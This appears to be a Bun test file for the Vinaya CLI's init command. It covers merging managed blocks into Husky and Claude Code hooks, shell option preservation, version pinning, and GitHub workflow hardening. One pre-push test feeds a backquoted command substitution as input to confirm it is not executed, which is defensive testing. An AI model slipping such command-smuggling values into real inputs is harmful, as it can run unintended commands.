    const run = sharedHookFixture('printf "Vinaya ran\\n"', { 'pre-commit': '#!/bin/bash -t\nfalse\n' })
    expect(run('pre-commit')).toMatchObject({ status: 0, stdout: '' })
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    expect(run('pre-commit')).toMatchObject({ status: 0, stdout: '' })
  })

  it.each(['set -e', 'export CHECKS="$HOME/checks"', '[ -n "${SKIP:-}" ] && exit 0'])(
    "runs Vinaya once when %s stands before husky's helper line",
    async (before) => {
      const run = sharedHookFixture('printf "Vinaya\\n"', {
        'pre-commit': `#!/bin/sh\n${before}\n. "$(dirname -- "$0")/_/husky.sh"\nprintf "project\\n"\n`
      })
      mkdirSync(join(root, '.husky/_'))
      writeFileSync(
        join(root, '.husky/_/husky.sh'),
        'if [ "${husky_skip_init:-}" != 1 ]; then\n  export husky_skip_init=1\n  sh -e "$0" "$@"\n  exit $?\nfi\n'
      )
      expect(await runInit(['--yes'], makeDeps())).toBe(0)
      expect(run('pre-commit')).toMatchObject({ status: 0, stdout: 'project\nVinaya\n' })
    }
  )

  const optionLines = [
    '#!/bin/sh -e',
    '#!/bin/sh -u',
    '#!/bin/sh -f',
    '#!/bin/bash -e',
    '#!/bin/bash -u',
    '#!/bin/bash -f',
    '#!/bin/bash -E',
    '#!/usr/bin/env -S bash -O extglob',
    '#!/usr/bin/env -S bash -l',
    ...(Bun.which('dash') ? ['-e', '-u', '-f'].map((flag) => `#!${Bun.which('dash')} ${flag}`) : []),
    ...['zsh', 'ksh'].flatMap((shell) => (Bun.which(shell) ? [`#!${Bun.which(shell)} -f`] : []))
  ]

  it.each(optionLines)('gives the project the same option state with and without Vinaya under %s', async (shebang) => {
    const report = 'set +o\nif [ -n "${BASH_VERSION:-}" ]; then shopt; fi\nenv | grep -i \'^vinaya_\' || :\n'
    const run = sharedHookFixture('printf "Vinaya ran\\n"', { 'pre-commit': `${shebang}\n${report}` })
    // A login shell's system profile rewrites PATH; this profile puts the stand-in first again.
    writeFileSync(join(root, '.bash_profile'), `PATH='${join(root, 'bin')}':$PATH\n`)
    const env = { HOME: root }
    const without = run('pre-commit', [], '', env)
    expect(without.status).toBe(0)
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    const shared = run('pre-commit', [], '', env)
    expect(shared.stderr).toBe(without.stderr)
    expect(shared).toMatchObject({ status: 0, stdout: `${without.stdout}Vinaya ran\n` })
  })

  it.each(['current', 'earlier'])(
    'runs the project and Vinaya once each after a second init without the manifest, from the %s shape',
    async (shape) => {
      const run = sharedHookFixture('printf "Vinaya\\n"', { 'pre-commit': '#!/bin/sh\nprintf "project\\n"\n' })
      const hook = join(root, '.husky/pre-commit')
      const original = readFileSync(hook, 'utf-8')
      expect(await runInit(['--yes'], makeDeps())).toBe(0)
      if (shape === 'earlier') {
        rmSync(hook)
        expect(await runInit(['--yes'], makeDeps())).toBe(0)
        const block = readFileSync(hook, 'utf-8').split('\n').slice(1).join('\n')
        writeFileSync(hook, `${original}\n${block}`, { mode: 0o755 })
      }
      rmSync(join(root, 'vinaya.config.json'))
      expect(await runInit(['--yes'], makeDeps())).toBe(0)
      expect(run('pre-commit')).toMatchObject({ status: 0, stdout: 'project\nVinaya\n' })
      expect(readFileSync(hook, 'utf-8').split('# >>> vinaya:managed:pre-commit >>>')).toHaveLength(2)
    }
  )

  function sharedHookFixture(npx: string, hooks: Record<string, string>) {
    mkdirSync(join(root, '.husky'), { recursive: true })
    mkdirSync(join(root, 'bin'))
    writeFileSync(join(root, 'bin/npx'), `#!/bin/sh\n${npx}\n`, { mode: 0o755 })
    for (const [name, script] of Object.entries(hooks)) {
      writeFileSync(join(root, '.husky', name), script, { mode: 0o755 })
    }
    // These fixtures exercise an ordinary push even when the outer runner is doing a ready push.
    const env = { ...process.env, PATH: `${join(root, 'bin')}:${process.env.PATH}`, VINAYA_PUSH_MODE: 'default' }
    return (name: string, args: string[] = [], input = '', extraEnv = {}, shellArgs?: string[]) => {
      const hook = join(root, '.husky', name)
      return spawnSync(shellArgs ? '/bin/sh' : hook, shellArgs ? [...shellArgs, hook, ...args] : args, {
        cwd: root,
        env: { ...env, ...extraEnv },
        input,
        encoding: 'utf-8'
      })
    }
  }

  it.each(['exec true', 'exit 0'])('runs Vinaya once after a project hook ending in %s', async (last) => {
    const project = `#!/bin/sh\nprintf 'project\\n'\n${last}\n`
    const run = sharedHookFixture('printf "Vinaya\\n"\nexit 7', {
      'pre-commit': project,
      'commit-msg': project,
      'pre-push': project
    })
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    for (const name of ['pre-commit', 'commit-msg', 'pre-push']) {
      const result = run(name, ['origin', 'other argument'])
      expect(result.status).not.toBe(0)
      expect(result.stdout).toBe('project\nVinaya\n')
    }
  })

  it('preserves errexit when Husky relaunches the hook and runs each step once on success', async () => {
    const run = sharedHookFixture('printf "Vinaya\\n"\nexit 7', {
      'pre-commit':
        '#!/bin/sh\n. "$(dirname -- "$0")/_/husky.sh"\nprintf "project\\n"\n[ "$1" = pass ]\nprintf "last\\n"\n'
    })
    mkdirSync(join(root, '.husky/_'))
    writeFileSync(
      join(root, '.husky/_/husky.sh'),
      'if [ "${husky_skip_init:-}" != 1 ]; then\n  export husky_skip_init=1\n  sh -e "$0" "$@"\n  exit $?\nfi\n'
    )
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    const refused = run('pre-commit', ['refuse'], '', {}, ['-e'])
    expect(refused.status).toBe(1)
    expect(refused.stdout).toBe('project\n')
    const passed = run('pre-commit', ['pass'])
    expect(passed.status).not.toBe(0)
    expect(passed.stdout).toBe('project\nlast\nVinaya\n')
  })

  it('runs the commit message gate after the project rewrites the message', async () => {
    const run = sharedHookFixture('for arg do if [ -f "$arg" ]; then cat "$arg"; fi; done', {
      'commit-msg': '#!/bin/sh\nprintf "rewritten\\n" > "$1"\nexit 0'
    })
    const message = join(root, 'commit message')
    writeFileSync(message, 'old\n')
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    const result = run('commit-msg', [message])
    expect(result.status).toBe(0)
    expect(result.stdout).toBe('rewritten\n')
  })

  it('feeds the pre-push arguments and ref input to both steps', async () => {
    const run = sharedHookFixture('printf "refs=<%s>\\n" "$VINAYA_PUSH_REFS"', {
      'pre-push': '#!/bin/sh\nprintf "arg=<%s>\\n" "$@"\ncat\nprintf "project done\\n"\n'
    })
    const args = ['my origin', 'a remote with spaces']
    const inputs = ['', '\n', 'one line\n', 'dollar $HOME\nbackquote `echo unexpected`\nbackslash \\\n\nlast\n\n']
    const before = inputs.map((input) => run('pre-push', args, input))
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    for (const [index, input] of inputs.entries()) {
      const result = run('pre-push', args, input)
      expect(result.status).toBe(0)
      expect(result.stdout).toBe(`${before[index]?.stdout}refs=<${input.replace(/\n+$/, '')}>\n`)
    }
  })

  it('runs Bash with extglob enabled by the project and rejects a mismatched child marker', async () => {
    const run = sharedHookFixture('printf "Vinaya\\n"\nexit 7', {
      'pre-commit':
        '#!/bin/bash\nshopt -s extglob\ncase "$1" in\n  @(origin|upstream)) printf "project\\n" ;;\n  *) exit 3 ;;\nesac\n'
    })
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    const passed = run('pre-commit', ['origin'])
    expect(passed.status).not.toBe(0)
    expect(passed.stdout).toBe('project\nVinaya\n')
    const refused = run('pre-commit', ['other'])
    expect(refused.status).toBe(3)
    expect(refused.stdout).toBe('')
    const wrongParent = run('pre-commit', ['origin'], '', { VINAYA_PROJECT_HOOK: 'not-the-parent' })
    expect(wrongParent.status).toBe(1)
    expect(wrongParent.stdout).toBe('')
    expect(wrongParent.stderr).toContain('started in an unexpected way')
  })

  it.skipIf(!Bun.which('zsh'))('reruns the original hook file under zsh', async () => {
    const run = sharedHookFixture('printf "Vinaya\\n"', {
      'pre-commit': '#!/usr/bin/env zsh\nprintf "%s\\n" "${0:t}" "$1"\nexec true\n'
    })
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    const result = run('pre-commit', ['two words'])
    expect(result.status).toBe(0)
    expect(result.stdout).toBe('pre-commit\ntwo words\nVinaya\n')
  })

  it('runs the other repository’s project and Vinaya hooks on a nested commit', async () => {
    const nested = join(root, 'nested')
    execFileSync('git', ['init', '--quiet', nested])
    const run = sharedHookFixture('printf "Vinaya %s\\n" "${PWD##*/}"', {
      'pre-commit':
        '#!/bin/sh\ngit -C nested -c user.name=Fixture -c user.email=test@example.invalid commit --quiet --allow-empty -m fixture\n'
    })
    const nestedHook = join(nested, '.git/hooks/pre-commit')
    writeFileSync(nestedHook, '#!/bin/sh\nprintf "nested project\\n"\n', { mode: 0o755 })
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    expect(
      await runInit(
        ['--yes'],
        makeDeps({
          detectRepo: async () => ({ repoRoot: nested, owner: 'acme', repo: 'nested' }),
          hookDirFor: () => '.git/hooks'
        })
      )
    ).toBe(0)
    const result = run('pre-commit')
    expect(result.status).toBe(0)
    expect(result.stderr).toContain('nested project\nVinaya nested\n')
    expect(result.stdout).toBe(`Vinaya ${root.split('/').at(-1)}\n`)
  })

  it('refuses a Python git hook before writing anything', async () => {
    mkdirSync(join(root, '.husky'))
    const hook = join(root, '.husky/pre-commit')
    const python = '#!/usr/bin/env python3\nraise SystemExit(4)\n'
    writeFileSync(hook, python, { mode: 0o755 })
    const before = readdirSync(root, { recursive: true }).sort()
    const original = process.stderr.write.bind(process.stderr)
    let stderr = ''
    process.stderr.write = ((chunk: string) => {
      stderr += chunk
      return true
    }) as typeof process.stderr.write
    try {
      expect(await runInit(['--yes'], makeDeps())).toBe(1)
    } finally {
      process.stderr.write = original
    }
    expect(stderr).toContain('.husky/pre-commit')
    expect(readdirSync(root, { recursive: true }).sort()).toEqual(before)
    expect(readFileSync(hook, 'utf-8')).toBe(python)
    expect(createdLabels).toEqual([])
  })

  it('shares a pre-existing hook and REFUSES a foreign workflow + root AGENTS.md', async () => {
    mkdirSync(join(root, '.husky'), { recursive: true })
    writeFileSync(join(root, '.husky/pre-commit'), '#!/usr/bin/env sh\nnpm run lint\n')
    mkdirSync(join(root, '.github/workflows'), { recursive: true })
    writeFileSync(join(root, CHECKS_WORKFLOW_PATH), 'name: not-ours\n')
    // A pre-existing root AGENTS.md is a refuse-if-foreign collision case
    // (it replaces the PR-template collision the old manifest carried).
    writeFileSync(join(root, DOCTRINE_POINTER_PATH), '# my own notes\n')

    const out = await captureStdout(() => runInit(['--yes'], makeDeps()))

    // Hook: adopter line and managed block both present.
    const hook = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    expect(hook).toContain('npm run lint')
    expect(hook).toContain('vinaya:managed:pre-commit')
    // foreign checks workflow: untouched, and REFUSE shown in the diff
    expect(readFileSync(join(root, CHECKS_WORKFLOW_PATH), 'utf-8')).toBe('name: not-ours\n')
    expect(out).toContain('REFUSE')
    expect(out).toContain(CHECKS_WORKFLOW_PATH)
    // foreign root AGENTS.md: untouched, and REFUSE shown in the diff
    expect(readFileSync(join(root, DOCTRINE_POINTER_PATH), 'utf-8')).toBe('# my own notes\n')
    expect(out).toContain(DOCTRINE_POINTER_PATH)
    expect(out).toContain(`Your ${DOCTRINE_POINTER_PATH} was not changed. Add this line to it:`)
    // the non-foreign review workflow still installs
    expect(existsSync(join(root, REVIEW_WORKFLOW_PATH))).toBe(true)
  })

  it('appends the managed block to a pre-existing Claude Code Stop-hook script, keeping the adopter lines (Test Plan item 3)', async () => {
    mkdirSync(join(root, '.claude/hooks'), { recursive: true })
    writeFileSync(
      join(root, CLAUDE_STOP_HOOK_SCRIPT_PATH),
      '#!/usr/bin/env sh\necho "an adopter-authored Stop hook, unrelated to vinaya"\n',
      { mode: 0o755 }
    )

    const out = await captureStdout(() => runInit(['--yes'], makeDeps()))

    const script = readFileSync(join(root, CLAUDE_STOP_HOOK_SCRIPT_PATH), 'utf-8')
    expect(script).toContain('an adopter-authored Stop hook, unrelated to vinaya')
    expect(script).toContain('vinaya:managed:track-transcript')
    expect(out).toContain(`append managed block to ${CLAUDE_STOP_HOOK_SCRIPT_PATH}`)
  })

  it('merges the Log hooks and the transcript Stop hook into an existing .claude/settings.json, keeping every setting and hook in it', async () => {
    mkdirSync(join(root, '.claude'), { recursive: true })
    const theirs = { matcher: 'Bash', hooks: [{ type: 'command', command: 'my-check' }] }
    writeFileSync(
      join(root, CLAUDE_SETTINGS_PATH),
      JSON.stringify({ permissions: { allow: ['Bash(ls:*)'] }, hooks: { PreToolUse: [theirs] } }, null, 2)
    )

    const out = await captureStdout(() => runInit(['--yes'], makeDeps()))

    const settings = JSON.parse(readFileSync(join(root, CLAUDE_SETTINGS_PATH), 'utf-8'))
    expect(settings.permissions).toEqual({ allow: ['Bash(ls:*)'] })
    expect(settings.hooks.PreToolUse[0]).toEqual(theirs)
    for (const event of CLAUDE_CODE_EVENTS) {
      expect(commandsFor(settings, event)).toContain(PUBLISHED_CLAUDE_LOG_HOOK())
    }
    expect(commandsFor(settings, 'Stop')).toContain(`$CLAUDE_PROJECT_DIR/${CLAUDE_STOP_HOOK_SCRIPT_PATH}`)
    expect(out).toContain(`merge  hooks into ${CLAUDE_SETTINGS_PATH}`)
    expect(out).not.toContain('REFUSE')
    expect(existsSync(join(root, CLAUDE_STOP_HOOK_SCRIPT_PATH))).toBe(true)
  })

  it('a second init changes neither hook file, and an earlier Log hook version is replaced rather than doubled', async () => {
    const first = await captureStdout(() => runInit(['--yes'], makeDeps()))
    const claude = readFileSync(join(root, CLAUDE_SETTINGS_PATH), 'utf-8')
    const codex = readFileSync(join(root, CODEX_HOOKS_PATH), 'utf-8')
    const second = await captureStdout(() => runInit(['--yes'], makeDeps()))
    expect(readFileSync(join(root, CLAUDE_SETTINGS_PATH), 'utf-8')).toBe(claude)
    expect(readFileSync(join(root, CODEX_HOOKS_PATH), 'utf-8')).toBe(codex)
    // The Codex trust steps are printed when the hooks file is written, not again when nothing changed.
    for (const step of CODEX_TRUST_STEPS) {
      expect(first).toContain(step)
      expect(second).not.toContain(step)
    }

    const earlier = 'npx --yes -p @attalabs/vinaya-log-sdk@0.0.1 vinaya-log hook claude-code'
    writeFileSync(join(root, CLAUDE_SETTINGS_PATH), claude.split(PUBLISHED_CLAUDE_LOG_HOOK()).join(earlier))
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const settings = readHooks(CLAUDE_SETTINGS_PATH)
    for (const event of CLAUDE_CODE_EVENTS) {
      const logHooks = commandsFor(settings, event).filter((c) => c.endsWith('vinaya-log hook claude-code'))
      expect(logHooks).toEqual([PUBLISHED_CLAUDE_LOG_HOOK()])
    }
  })

  it('REFUSES a foreign .vinaya/doc-owners rather than overwriting it', async () => {
    mkdirSync(join(root, '.vinaya'), { recursive: true })
    writeFileSync(join(root, DOC_OWNERS_PATH), '# adopter-authored bindings\napp/** docs/app.md\n')

    const out = await captureStdout(() => runInit(['--yes'], makeDeps()))

    expect(readFileSync(join(root, DOC_OWNERS_PATH), 'utf-8')).toBe('# adopter-authored bindings\napp/** docs/app.md\n')
    expect(out).toContain('REFUSE')
    expect(out).toContain(DOC_OWNERS_PATH)
  })
})

describe('workflows', () => {
  it('splits review authority into default-branch-only workflows', async () => {
    await runInit(['--yes'], makeDeps())
    const checks = readFileSync(join(root, CHECKS_WORKFLOW_PATH), 'utf-8')
    const review = readFileSync(join(root, REVIEW_WORKFLOW_PATH), 'utf-8')
    const verdict = readFileSync(join(root, REVIEW_VERDICT_WORKFLOW_PATH), 'utf-8')
    expect(checks).toContain('pull_request')
    expect(checks).not.toContain('issue_comment')
    const sigil = '$'
    // Authority half: pull_request_target + explicit default-branch checkout.
    // A PR must not choose either the workflow definition or executable code.
    expect(review).toContain('pull_request_target:')
    expect(review).not.toContain('\n  pull_request:\n')
    expect(review).toContain(`ref: ${sigil}{{ github.event.repository.default_branch }}`)
    expect(review).not.toContain(`ref: ${sigil}{{ github.event.pull_request.head.sha }}`)
    expect(review).not.toContain('refs/pull/')
    expect(review).not.toContain('issue_comment')
    // Verdict half: comment-triggered, VERDICT-guarded before checkout cost,
    // evaluator holds no write permission, retrigger re-runs the required run.
    expect(verdict).toContain('issue_comment')
    expect(verdict).toContain('VERDICT')
    expect(verdict).toContain('actions: write')
    expect(verdict).toContain('gh run rerun')
    expect(verdict).toContain('vinaya-review.yml')
    expect(verdict).toContain(`ref: ${sigil}{{ github.event.repository.default_branch }}`)
    expect(verdict).not.toContain(`ref: ${sigil}{{ steps.pr.outputs.sha }}`)
    expect(verdict).not.toContain('refs/pull/')
    // Assert the INVOCATION, pin included — not the bare subcommand string,
    // which also appears as the job's `name:` and would keep passing even if
    // the run step lost its invocation entirely.
    expect(checks).toContain(`${PUBLISHED_PROGRAM('check')} --all --diff-only`)
    // PR_NUMBER wiring is what makes the review-gate adapter EVALUATE —
    // without it the check reads "local dev" and exits 0 unconditionally,
    // a vacuous gate (PR #813 review blocker). Guard all three PR-facing
    // workflows.
    expect(review).toContain('PR_NUMBER')
    expect(checks).toContain('PR_NUMBER')
    expect(verdict).toContain('PR_NUMBER')
    expect(verdict).toContain('steps.pr.outputs.number')
    // PR_BODY wiring is what makes test-plan/closes-n EVALUATE — neither
    // fetches the body itself, both read `process.env.PR_BODY` only, so an
    // unwired job passes them vacuously regardless of the PR's real content
    // (found live: reproduced against a real adopter repo's real CI run).
    // The checks job runs `check --all --diff-only` (test-plan/closes-n
    // included) and needs it, read live over REST (once per run, into the
    // forge snapshot) rather than from the event payload (a rerun of an old
    // run must read the CURRENT body); the
    // review job runs only `check review-gate` now (#870), which never
    // reads PR_BODY, so it must NOT carry this wiring — re-adding it would
    // regress to the exact bug this fix closes.
    expect(checks).toContain('gh api "repos/{owner}/{repo}/pulls/$PR_NUMBER"')
    expect(checks).not.toContain('gh pr view')
    expect(checks).not.toContain('github.event.pull_request.body')
    expect(review).not.toContain('github.event.pull_request.body')
    // review-gate is the review job's sole check (#870) — decoupled from the
    // PR_BODY-driven check --all it used to run.
    expect(review).toContain(`${PUBLISHED_PROGRAM('check')} review-gate`)
    expect(review).not.toContain('check --all')
    // A body-only edit must re-trigger the checks workflow so test-plan/
    // closes-n re-evaluate against the corrected body (#870).
    expect(checks).toContain('edited')
    // Per-check step summary: the job's one check name names no check, so a
    // red run's guilty check must be readable on the run's Summary page.
    // pipefail guards the tee that captures it — the default run shell is
    // `bash -e` WITHOUT pipefail, so an unguarded pipe would report a red
    // suite green. `!cancelled()` (not `always()`): the concurrency group
    // cancels superseded runs routinely, and their half-captured output is
    // noise.
    expect(checks).toContain('GITHUB_STEP_SUMMARY')
    expect(checks).toContain('set -o pipefail')
    // `${'$'}` keeps the literal out of noTemplateCurlyInString's sights,
    // same dodge as the vendored describe's SIGIL helper.
    expect(checks).toContain(`if: ${'$'}{{ !cancelled() }}`)
  })

  it('no workflow re-runs the review gate when CI completes — a verdict comment is the only re-trigger', async () => {
    // The gate answers for the review verdicts alone, so a CI run finishing
    // tells it nothing and there is nothing for a `workflow_run` trigger to
    // refresh. A verdict comment still re-evaluates it, through the verdict
    // workflow's own rerun of this workflow's run.
    await runInit(['--yes'], makeDeps())
    const review = readFileSync(join(root, REVIEW_WORKFLOW_PATH), 'utf-8')
    const verdict = readFileSync(join(root, REVIEW_VERDICT_WORKFLOW_PATH), 'utf-8')
    expect(existsSync(join(root, '.github/workflows/vinaya-review-retrigger.yml'))).toBe(false)
    for (const wf of readdirSync(join(root, '.github/workflows'))) {
      expect(`${wf}: ${readFileSync(join(root, '.github/workflows', wf), 'utf-8').includes('workflows: [CI]')}`).toBe(
        `${wf}: false`
      )
    }
    expect(review).not.toContain('workflow_run:')
    // vinaya-review.yml triggers only on pull_request_target now — no
    // second event to guard the required job against.
    expect(review).not.toContain("if: github.event_name == 'pull_request_target'")
    expect(verdict).toContain('gh run rerun')
    expect(verdict).toContain('vinaya-review.yml')
  })
})

// atta-labs/attalabs#929. In a repo whose workspaces glob reaches a member named
// `@attalabs/vinaya`, npm resolves `npx --yes @attalabs/vinaya` to that local
// member — the decision is made on the package NAME, before any version spec is
// read — and execs its unbuilt `bin`, so every generated job died with `sh:
// vinaya: command not found`. Both shapes are asserted here: a test that only
// asserted the old string was asserting the defect.
describe('generated workflows: published vs vendored invocation (atta-labs/attalabs#929)', () => {
  const WORKFLOWS = [CHECKS_WORKFLOW_PATH, REVIEW_WORKFLOW_PATH, REVIEW_VERDICT_WORKFLOW_PATH, ARCHIVIST_WORKFLOW_PATH]
  const VENDORED_BIN = 'node apps/cli/dist/index.js'

  /** Make the fixture a repo that vendors the CLI as a workspace member. */
  function vendorVinaya(dir = 'apps/cli'): void {
    writeFileSync(
      join(root, 'package.json'),
      `${JSON.stringify({ name: 'vinaya', private: true, workspaces: ['apps/*', 'packages/*'] }, null, 2)}\n`
    )
    mkdirSync(join(root, dir), { recursive: true })
    writeFileSync(
      join(root, dir, 'package.json'),
      `${JSON.stringify(
        {
          name: '@attalabs/vinaya',
          version: '0.4.6',
          bin: { vinaya: './dist/index.js' },
          scripts: { build: 'bun scripts/build.ts' }
        },
        null,
        2
      )}\n`
    )
  }

  function generated(): Map<string, string> {
    return new Map(WORKFLOWS.map((p) => [p, asCommandWords(readFileSync(join(root, p), 'utf-8'), VENDORED_BIN)]))
  }

  it('leaves no tracked hook behind when eject removes the ones it created in this layout', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps({ hookDirFor: () => '.vinaya/hooks' })))
    expect(existsSync(join(root, '.vinaya/hooks/pre-commit'))).toBe(true)
    await captureStdout(() => runEject(['--yes'], ejectDeps()))
    for (const name of ['pre-commit', 'commit-msg', 'pre-push']) {
      expect(existsSync(join(root, '.vinaya/hooks', name))).toBe(false)
    }
  })

  /**
   * One `KEY: ${{ expression }}` env line. Assembled from `SIGIL` rather than
   * written inline so the literals here carry no `${`, which reads as a broken
   * JS template to the linter.
   */
  const SIGIL = '$'
  function expr(key: string, expression: string): string {
    return `${key}: ${SIGIL}{{ ${expression} }}`
  }

  function occurrences(files: Map<string, string>, needle: string): number {
    let n = 0
    for (const content of files.values()) {
      const invocations = content
        .replaceAll(`npx --yes -p @attalabs/vinaya@${OWN_VERSION} vinaya-audit`, `${PUBLISHED_RUN} audit`)
        .replaceAll('bun harness/processes/vinaya-strict/gates/ring2-audits/audit.ts', `${VENDORED_BIN} audit`)
      n += invocations.split(needle).length - 1
    }
    return n
  }

  /** The steps of the archivist workflow that name the Log token, each by its `name:`. */
  function archivistStepsWithLogToken(): string[] {
    const wf = readFileSync(join(root, ARCHIVIST_WORKFLOW_PATH), 'utf-8')
    return wf
      .split(/\n(?= {6}- )/)
      .filter((step) => step.includes('VINAYA_LOG_TOKEN'))
      .map((step) => /- (?:name|uses): (.+)/.exec(step)?.[1] ?? step)
  }

  for (const [form, prepare] of [
    ['an adopter', () => {}],
    ['this repository', () => vendorVinaya()]
  ] as const) {
    it(`${form}: the archivist workflow gives the Log token to the post-merge archive step and no other step`, async () => {
      prepare()
      await captureStdout(() => runInit(['--yes'], makeDeps()))
      const wf = readFileSync(join(root, ARCHIVIST_WORKFLOW_PATH), 'utf-8')
      expect(archivistStepsWithLogToken()).toEqual(['Run vinaya-archive'])
      expect(wf.split('\n').filter((line) => line.includes('VINAYA_LOG_TOKEN'))).toHaveLength(1)
      expect(wf).toContain(expr('VINAYA_LOG_TOKEN', 'secrets.VINAYA_LOG_TOKEN'))
      const postMerge = wf.split('\n  post-merge:')[1]?.split('\n  issue-closed:')[0] ?? ''
      expect(postMerge).toContain('VINAYA_LOG_TOKEN')
    })

    it(`${form}: only the post-merge archive step runs unattended`, async () => {
      prepare()
      await captureStdout(() => runInit(['--yes'], makeDeps()))
      const wf = readFileSync(join(root, ARCHIVIST_WORKFLOW_PATH), 'utf-8')
      const { jobs } = parse(wf) as {
        jobs: Record<string, { steps: { name?: string; env?: Record<string, string> }[] }>
      }
      const unattendedSteps = Object.entries(jobs).flatMap(([job, { steps }]) =>
        steps
          .filter((step) => step.env?.VINAYA_UNATTENDED !== undefined)
          .map((step) => [job, step.name, step.env?.VINAYA_UNATTENDED])
      )
      expect(unattendedSteps).toEqual([['post-merge', 'Run vinaya-archive', '1']])
    })
  }

  it('ordinary adopter: published npx invocation everywhere, and NO build step', async () => {
    // The constraint: an adopter has no local copy to build and must not pay
    // for a problem they do not have.
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()

    // Fourteen invocations (the archivist's issue-closed job and its daily catch-up add one each, the checks, review and verdict jobs each write their forge snapshot with `pr snapshot`, and the review workflow's evidence-fresh job writes its own and runs `check evidence-fresh`) — the "Export task-log artifact" step task-log-v1
    // task 4 added is deleted outright (task-files-v1 6, O1/O2): telemetry
    // delivers live to a configured server destination now, so there is no
    // artifact left to export.
    // One more is no job's own run: the command the waiting review gate tells a person to use.
    expect(occurrences(files, `${PUBLISHED_RUN} `)).toBe(15)
    // …and none of them unpinned. An unpinned `npx` is NOT "latest". Where
    // the generated checks workflow carries an install step — only when the
    // adopter declares `ci.setup` — a repo carrying `@attalabs/vinaya` as a
    // devDependency resolves `node_modules/.bin/vinaya` instead of the
    // registry: measured 2026-08-17, the same bare command gave 0.8.2 inside
    // atta-labs/attalabs, which declares `ci.setup`, and 0.9.0 in /tmp. There
    // the CI version was an accident of a devDependency no workflow
    // referenced. With no `ci.setup` declared no install step is generated at
    // all, so a bare spec resolved registry latest (atta-labs/vinaya#86).
    expect(occurrences(files, 'npx --yes @attalabs/vinaya ')).toBe(0)
    expect(occurrences(files, 'npx --yes @attalabs/vinaya@latest')).toBe(0)
    expect(occurrences(files, 'node apps/cli/dist/index.js')).toBe(0)
    for (const content of files.values()) {
      expect(content).not.toContain('setup-bun')
      expect(content).not.toContain('bun install')
      expect(content).not.toContain('Build the vendored Vinaya CLI')
    }
  })

  it('every workflow and hook invocation is pinned, all to the generator’s own version', async () => {
    // The symmetry atta-labs/vinaya#86 restored. The two emitters share one
    // `ownVersion()`; a second version source appearing on either side would
    // let them drift, which is exactly the state that made an adopter's CI
    // version an untracked accident. Reading the version from the package
    // here — rather than hard-coding it — is what makes a drift visible.
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const hooks = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    const specs: string[] = []
    for (const content of [...generated().values(), hooks]) {
      for (const m of content.matchAll(/npx --yes (?:-p )?@attalabs\/vinaya@([^\s]+)/g)) specs.push(m[1] ?? '')
    }
    // Count, not just uniqueness: a set-only assertion would still pass if the
    // workflows lost their pin entirely and the hook alone contributed the
    // single value. Fourteen workflow invocations (O4, issue-545: the
    // archivist's post-merge job now also self-archives the tranche; its
    // issue-closed job does the same for a hand-closed task; the checks,
    // review and verdict jobs each write their forge snapshot; the review
    // workflow's evidence-fresh job writes its own and runs the check) plus
    // one hook — the "Export task-log artifact" step task-log-v1 task 4 added is
    // deleted outright (task-files-v1 6, O1/O2).
    // One more is the command the waiting review gate tells a person to use.
    expect(specs).toHaveLength(16)
    expect([...new Set(specs)]).toEqual([OWN_VERSION])
  })

  it('the PR-triggered workflows carry a concurrency group — one run per PR', async () => {
    // `vinaya pr create` opens the PR and applies its tranche label straight
    // after, so `opened` and `labeled` arrive together and GitHub starts TWO
    // runs of the same workflow. Both report under one check name and the
    // merge box counts both, so one can go green while its twin holds a
    // stale red that no later verdict clears — measured live on
    // atta-labs/vinaya#18, two runs in the same second, one of each.
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()

    for (const path of [CHECKS_WORKFLOW_PATH, REVIEW_WORKFLOW_PATH]) {
      const wf = files.get(path) ?? ''
      expect(`${path}: ${wf.includes('concurrency:')}`).toBe(`${path}: true`)
      expect(wf).toContain('cancel-in-progress: true')
      // Keyed per PR, not per workflow — a global group would serialize
      // unrelated pull requests.
      expect(wf).toContain('github.event.pull_request.number')
      // The SHA half is load-bearing: keyed on the PR alone, a rerun of an
      // EARLIER commit's run (which the verdict retrigger performs) lands in
      // the same group and cancels the CURRENT commit's run. Measured on
      // PR #22 — the current run was cancelled after one second.
      expect(wf).toContain('github.event.pull_request.head.sha')
    }
  })

  it('the verdict workflow and the archivist workflow deliberately carry NO concurrency group', async () => {
    // vinaya-review-verdict.yml: self-hosting.md's "One run per pull
    // request" section — serializing the verdict evaluator would delay the
    // retrigger that exists to clear a red gate promptly, and (unlike
    // ci.yml/vinaya-checks.yml) a cancelled evaluation is a verdict that
    // never answers. vinaya-archivist.yml: its three jobs fire on disjoint
    // events (push to main, a daily schedule, workflow_dispatch) and the
    // post-merge job archives a SPECIFIC merge SHA — cancelling an
    // in-progress run for a newer trigger could skip that merge's
    // provenance entirely, unlike the pure-re-evaluation jobs a concurrency
    // group is safe for elsewhere in this file.
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()
    for (const path of [REVIEW_VERDICT_WORKFLOW_PATH, ARCHIVIST_WORKFLOW_PATH]) {
      const wf = files.get(path) ?? ''
      expect(`${path}: ${wf.includes('concurrency:')}`).toBe(`${path}: false`)
    }
  })

  it('the archivist workflow archives the tranche when a labeled task Issue closes without a merge', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const wf = generated().get(ARCHIVIST_WORKFLOW_PATH) ?? ''
    expect(wf).toContain('  issues:\n    types: [closed]\n')
    const job = wf.split('\n  issue-closed:')[1]?.split('\n  daily-drift:')[0] ?? ''
    expect(job).not.toBe('')
    // Runs only for an Issue that carries a tranche label, and reads the slug
    // from that label — never from a branch name.
    expect(job).toContain("contains(join(github.event.issue.labels.*.name, ','), 'vinaya/tranche:')")
    expect(job).toContain('ltrimstr("vinaya/tranche:")')
    expect(job).not.toContain('headRefName')
    expect(job).toContain('archive tranche "$SLUG" --yes')
